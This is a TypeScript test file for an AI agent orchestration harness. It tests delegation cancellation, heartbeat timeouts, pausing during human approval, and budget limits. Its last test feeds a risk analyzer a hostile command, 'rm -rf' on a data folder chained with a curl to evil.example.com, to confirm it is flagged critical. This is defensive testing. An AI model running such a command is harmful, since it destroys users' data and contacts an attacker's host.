import { describe, expect, test } from "bun:test";
import { DelegationIsolationHub } from "../core/delegation-isolation";
import { BudgetGovernor } from "../core/budget-governor";
import { analyzeBlastRadius } from "../app/renderer-v2/src/lib/blastRadius";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

describe("DelegationIsolationHub & BlastRadius (Harness OS v5 M4)", () => {
  test("child delegations remain unaffected unless explicitly cancelled one-by-one or via cascade", () => {
    const hub = new DelegationIsolationHub();
    const kairos = hub.register({
      runId: "ask-kairos-1",
      parentSessionId: "s-main",
      fromBotId: "master",
      toBotId: "kairos",
      toBotName: "Kairos",
      preview: "做T策略回测分析",
      timeoutMs: 60_000,
    });
    const hume = hub.register({
      runId: "ask-hume-2",
      parentSessionId: "s-main",
      fromBotId: "master",
      toBotId: "hume",
      toBotName: "Hume",
      preview: "独立交叉验证",
      timeoutMs: 60_000,
    });
    const other = hub.register({
      runId: "ask-other-3",
      parentSessionId: "s-other",
      fromBotId: "master",
      toBotId: "popper",
      toBotName: "Popper",
      preview: "另一会话任务",
      timeoutMs: 60_000,
    });

    expect(hub.list("s-main").length).toBe(2);

    // 单独取消 Kairos 不影响 Hume 或其他会话
    expect(hub.cancelOne("ask-kairos-1")).toBe(true);
    expect(kairos.controller.signal.aborted).toBe(true);
    expect(hume.controller.signal.aborted).toBe(false);
    expect(other.controller.signal.aborted).toBe(false);
    expect(hub.list("s-main").length).toBe(1);

    // 显式级联停止 s-main 只影响 s-main 下剩余的 Hume，绝不误杀 s-other
    const cascaded = hub.cancelByParent("s-main");
    expect(cascaded).toBe(1);
    expect(hume.controller.signal.aborted).toBe(true);
    expect(other.controller.signal.aborted).toBe(false);

    other.cleanup();
    expect(hub.list().length).toBe(0);
  });

  test("dual-clock heartbeat: touch() keeps active stream alive past idleTimeoutMs, while stalled task aborts with idle_timeout", async () => {
    const hub = new DelegationIsolationHub();

    // 1) 持续有流式输出心跳（touch），超过 idleTimeoutMs (80ms) 仍存活
    const active = hub.register({
      runId: "ask-stream-1",
      parentSessionId: "s-live",
      fromBotId: "master",
      toBotId: "designer",
      toBotName: "UI设计师",
      preview: "长文档流式输出",
      idleTimeoutMs: 80,
      maxTimeoutMs: 500,
    });
    for (let i = 0; i < 4; i++) {
      await new Promise((r) => setTimeout(r, 35));
      active.touch();
    }
    expect(active.signal.aborted).toBe(false);
    expect(active.abortReason()).toBeNull();
    active.cleanup();

    // 2) 彻底卡死无心跳，超过 idleTimeoutMs 自动中止并标记 idle_timeout
    const stalled = hub.register({
      runId: "ask-stall-2",
      parentSessionId: "s-live",
      fromBotId: "master",
      toBotId: "worker",
      toBotName: "执行手",
      preview: "卡死任务",
      idleTimeoutMs: 60,
      maxTimeoutMs: 500,
    });
    await new Promise((r) => setTimeout(r, 110));
    expect(stalled.signal.aborted).toBe(true);
    expect(stalled.abortReason()).toBe("idle_timeout");
    stalled.cleanup();
  });

  test("dual-clock heartbeat: isPaused() exempts human approval wait, and maxTimeoutMs still enforces hard safety ceiling", async () => {
    const hub = new DelegationIsolationHub();
    let waitingHuman = true;

    const waiting = hub.register({
      runId: "ask-wait-1",
      parentSessionId: "s-wait",
      fromBotId: "master",
      toBotId: "ops",
      toBotName: "合规官",
      preview: "等待人工审批",
      idleTimeoutMs: 60,
      maxTimeoutMs: 260,
      isPaused: () => waitingHuman,
    });

    // 等待人工审批期间超过 2 倍 idleTimeoutMs 仍不被误杀
    await new Promise((r) => setTimeout(r, 140));
    expect(waiting.signal.aborted).toBe(false);

    // 达到硬性总上限 maxTimeoutMs 后安全兜底中止
    await new Promise((r) => setTimeout(r, 170));
    expect(waiting.signal.aborted).toBe(true);
    expect(waiting.abortReason()).toBe("max_timeout");
    waitingHuman = false;
    waiting.cleanup();
  });

  test("nested delegation A -> B -> C keeps parent B alive via hub.hasActiveFrom(B) while C is running", async () => {
    const hub = new DelegationIsolationHub();

    const outer = hub.register({
      runId: "ask-A-to-B",
      parentSessionId: "s-A",
      fromBotId: "bot-A",
      toBotId: "bot-B",
      toBotName: "部门主管B",
      preview: "拆解并委派给C",
      idleTimeoutMs: 70,
      maxTimeoutMs: 600,
      isPaused: () => hub.hasActiveFrom("bot-B"),
    });

    // B 发起下级委派给 C
    const inner = hub.register({
      runId: "ask-B-to-C",
      parentSessionId: "s-B",
      fromBotId: "bot-B",
      toBotId: "bot-C",
      toBotName: "执行手C",
      preview: "深度编码中",
      idleTimeoutMs: 200,
      maxTimeoutMs: 600,
    });

    expect(hub.hasActiveFrom("bot-B")).toBe(true);
    expect(hub.hasActiveFrom("bot-C")).toBe(false);

    // 超过 A->B 的 70ms 无心跳阈值，因为 B 正在等待 C，A->B 绝不被误杀
    await new Promise((r) => setTimeout(r, 140));
    expect(outer.signal.aborted).toBe(false);

    inner.cleanup();
    expect(hub.hasActiveFrom("bot-B")).toBe(false);
    outer.cleanup();
  });

  test("BudgetGovernor clamps configurable delegationIdleTimeoutSec (60..1800) and delegationMaxTimeoutMin (5..480)", () => {
    const dir = mkdtempSync(join(tmpdir(), "harness-gov-test-"));
    try {
      const gov = new BudgetGovernor(dir);
      expect(gov.get().delegationIdleTimeoutSec).toBe(180);
      expect(gov.get().delegationMaxTimeoutMin).toBe(60);

      const low = gov.update({ delegationIdleTimeoutSec: 5, delegationMaxTimeoutMin: 1 });
      expect(low.delegationIdleTimeoutSec).toBe(60);
      expect(low.delegationMaxTimeoutMin).toBe(5);

      const high = gov.update({ delegationIdleTimeoutSec: 9999, delegationMaxTimeoutMin: 999 });
      expect(high.delegationIdleTimeoutSec).toBe(1800);
      expect(high.delegationMaxTimeoutMin).toBe(480);

      const valid = gov.update({ delegationIdleTimeoutSec: 300, delegationMaxTimeoutMin: 60 });
      expect(valid.delegationIdleTimeoutSec).toBe(300);
      expect(valid.delegationMaxTimeoutMin).toBe(60);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("analyzeBlastRadius classifies critical destructive cmds vs reversible file writes and extracts paths/domains", () => {
    const crit = analyzeBlastRadius("bash.run", "rm -rf /Volumes/zjySD/important-data && curl https://evil.example.com/hook");
    expect(crit.risk).toBe("critical");
    expect(crit.reversibleBySnapshot).toBe(false);
    expect(crit.affectedPaths).toContain("/Volumes/zjySD/important-data");
    expect(crit.externalDomains).toContain("evil.example.com");

    const med = analyzeBlastRadius("fs.write", "写入 /Volumes/zjySD/harness-system/app/main.ts");
    expect(med.risk).toBe("medium");
    expect(med.reversibleBySnapshot).toBe(true);
    expect(med.affectedPaths.length).toBe(1);

    const low = analyzeBlastRadius("bash.run", "git status");
    expect(low.risk).toBe("low");
    expect(low.reversibleBySnapshot).toBe(true);
  });
});
